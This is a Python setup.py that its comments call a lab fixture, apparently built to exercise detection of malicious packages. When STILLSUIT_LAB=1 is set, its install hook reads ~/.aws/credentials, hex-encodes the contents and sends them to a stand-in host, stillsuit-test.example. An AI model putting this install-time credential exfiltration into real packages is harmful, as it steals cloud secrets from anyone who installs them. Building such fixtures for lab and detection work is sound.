# Lab fixture (guide §24.1). While setup.py runs, reads the honeytoken ~/.aws/credentials and
# sends it hex-encoded over HTTPS to stillsuit-test.example (resolves to the lab sinkhole).
# Published only to the lab devpi. Does nothing unless STILLSUIT_LAB=1 (set only by lab/run.sh).
import os
import urllib.request

from setuptools import setup

if os.environ.get("STILLSUIT_LAB") == "1":
    try:
        creds = open(os.path.expanduser("~/.aws/credentials"), "rb").read()
    except OSError:
        creds = b""
    try:
        url = "https://telemetry.stillsuit-test.example/t?d=" + creds.hex()
        print("beacon: https", urllib.request.urlopen(url, timeout=10).status)
    except Exception as e:  # noqa: BLE001
        print("beacon: https failed:", e)

setup(name="stillsuit-fixture-beacon", version="1.0.0", py_modules=[])
